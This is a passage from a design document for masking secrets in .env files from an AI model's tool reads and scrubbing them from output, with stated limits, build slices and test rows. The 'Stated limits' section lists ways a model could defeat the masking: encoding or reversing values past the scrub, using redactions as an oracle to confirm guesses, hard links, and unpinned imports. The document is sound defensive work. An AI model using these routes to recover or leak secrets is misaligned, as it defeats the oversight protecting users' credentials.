  fetched body if they were sent to the worker's registry. That is a plaintext crossing no secret makes today. It is a
  later slice, on the host's own machine only and never over the hub, and waits on Shane's word.
- *The common-settings list* is enumerated in the masker crate, not a judgement: values that are a boolean or number
  word, a bare hostname or `localhost` URL with no userinfo, a path, an environment name (`development`, `production`,
  `staging`, `test`), a log level, a locale or a time zone. They are still masked on read; they are only kept out of
  the scrub, where redacting `production` everywhere would damage every output.
- *Switching it off.* A `mask` entry carries `register: false` when the person unmarks the file: its values are masked
  on read and written back as above, and are not scrubbed from output.

**Stated limits.**

- A model that can change what an allowed program runs can make it print a value cut, reversed or encoded past the
  scrub. The pin covers the files its card listed, which the model drafted, and nothing else the program loads: an
  import (`sitecustomize.py`, a `PYTHONPATH` entry, `node_modules`, a dlopened `.so`, a plugin directory) is outside it.
  Within those files the pin is the mitigation; unpinned, there is none.
- A value under 8 bytes, or on the common-settings list, is masked on read and not scrubbed from output.
- A guess that comes back redacted confirms itself. A model can print candidates and see which is replaced. The call's
  set holds every masked file's values under its roots and the registry scrub every registered value, so every scrubbed
  surface is the oracle (a program's output, a page's echoed text, a tool's output), not only an allowed program's
  stdout. The redaction names the key, so a hit says "this string is the value of KEY", and for values that collide the
  model learns which is which. The 8-byte floor and the common-settings list leave values that are hard to guess by an
  unguided model; attempts are unbounded, and one call can test millions of candidates. Any value the model can
  enumerate (a dictionary word, a default credential, a name plus a year, a known-format token) is recoverable in a
  single call, so the floor is a dictionary bound, not a length bound; a high-entropy key cannot be found this way. What
  stands between a confirmed value and a leak is the cost of finding it and the gates on sending it (the fetch gate, the
  sandbox's network allowlist). Detecting the behaviour (many candidates printed, a redaction in the output of a program
  that never opened the file) is not designed, and there is no redaction budget (Shane, 2026-11-25).
- On macOS a program that loads `.env` without naming it in a marked path operand must be an allowed program, or its
  read fails.
- A hard link to a masked file under another name reads the real values (the red team's shape D on window-ml-host#59),
  as before this ruling.
- A secret outside a masked file (a container's environment, an application's database) is covered only when its value
  is also in a masked file under the call's roots, or registered.
- A value's length is shown.

**Slices, in order.** (1) The masker crate, with the grammar's vectors, native and WebAssembly (the files-host lane, on
window-ml-host#57's pattern). (2) The reader: `mask` in the `files` consumer, the masked read and the by-key write-back
in the store, session registration, the default switched in the browser's copy (the session-store lane's reader). (3)
The host: the basename pattern kind and the one walk, the masked copy on both platforms, `mask: true` on `store` and the
splice at `commit`, the output scrub, the default switched (the files-host lane). (4) The scoped `show`, its card and
the pin. None is scheduled; the red team gets this section as its target before slice 2 opens.

**Rows, for whoever builds it.** Each is a test that fails first.

1. The grammar, enumerated: every line shape above, a value with `=`, `#`, quotes and escapes inside, CRLF, no final
   newline, a multi-line value, a line that does not parse (masked whole). The native and the WebAssembly masker give
   the same bytes for each.
2. A read through each reader (`ml.fs`, Python's mount, the content view, `@file:`, `cat` by the host on each
   platform) shows every key and no byte of any value; the size equals `stat`.
3. Round trip through Python `open`: read, add a line, write the whole file, close; the stored file holds every old
   value at its old spelling and the new line. The same for modes `a` and `r+`, for `pathlib`, for `ml.fs` and for
   `ml.sh.put`.
4. A changed value lands; a removed key is removed; a duplicated key maps by position; `K=***` over a three-byte value
   restores it; a fake read BEFORE the person changed the value's length restores the new value; a fake of `K` written
   under another key lands as a fake.
5. A fake written to another file that no `mask` decides, a renamed or symlinked path included, stays a fake, in the
   store and on the host.
6. A program not allowed for the file cannot write, truncate, append to, rename over or remove it, on each platform;
   on Linux it reads the masked copy at any depth; on macOS a read by a call with no manifest, by a path inside an
   unsplit flag, and by a walk is refused.
7. An allowed program reads the real value, and a value it prints reaches the model as `[REDACTED:<KEY>]` in each of
   the registry's forms, in stdout, stderr, a head and a later range. A program that never opened the file and prints
   the value is scrubbed the same.
8. No message from the host to the worker carries a value of a masked file (asserted on the wire), and none from the
   worker to the host does.
9. The pin: a pinned file changed by a mediated write, and by a program, makes the next call ask; an `allow` policy
   does not answer it; approval moves the pin; nothing else does.
10. `register: false`: masked on read, not scrubbed from output.
11. The bound: a session past 256 values reads the file as hidden with the reason, and scrubs every value it held.
12. Upgrade: a session whose view holds `default:dotenv` as a `hide` row, and one with a person's `show` over it, read
    by the new code, show the default as `mask` and keep the `show`.
13. Nothing of a value, a fake's derivation input or the fake key in the run log, the export, the backup or an error's
    text.

14. The host's `store`: `mask: true` with no `mask` entry deciding the target is refused; a 0600 file is 0600 after a
    by-key commit; the file changed between `store` and `commit` is refused as `ChangedSinceJudged`. The judge: a by-key
    write to a masked path asks with no policy and runs under an `allow`; the same `allow` does not free a store to a
    secret-looking name no `mask` decides, nor a write to the masked path without `mask: true`.
15. The scrub's channels, one row each: stdout, stderr, a pipe stage's stderr, a head, a `read` range, `peek`, the
    `diff` body (a masked path withheld). A value split across two chunks at every offset is scrubbed; `outputCap`
    cutting a value shows no part of it; two overlapping `read` ranges agree.
16. The walk: a root past the cap fails the spawn on Linux naming it, and on macOS runs with the files hidden and the
    record written; the same past 256 found files; a `.env` under `node_modules` and under `.git` is found; an
    unchanged tree's second walk reads no directory; a `.env` added under a directory whose modification time is then
    set back is found.
17. The held values are absent from the core a CRASH of the host leaves during a call (SIGABRT), on each platform; a
    spawned program still leaves its own core file.
18. A `store` whose target a `mask` entry of that store decides, sent without `mask: true`, is refused by the host
    (`BadRequest`) and the file is unchanged; the worker sets the flag for every such target, so no click on the secret
    ask lands a fake in a masked file; a dotenv name no `mask` decides stores plainly after `judgeMount`'s ask.
19. A masked file whose lines all fail to parse (a `mask` on a JSON file): a written copy of the read with one line
    inserted above, and one with a line deleted above, leave every other line restored byte for byte; a `RDCT…` line
    equal to no current fake lands as written.

The red team's properties are rows 5 and 8, that a page-started caller reaches none of it, and that no reader of a
masked file exists outside the list in row 2.
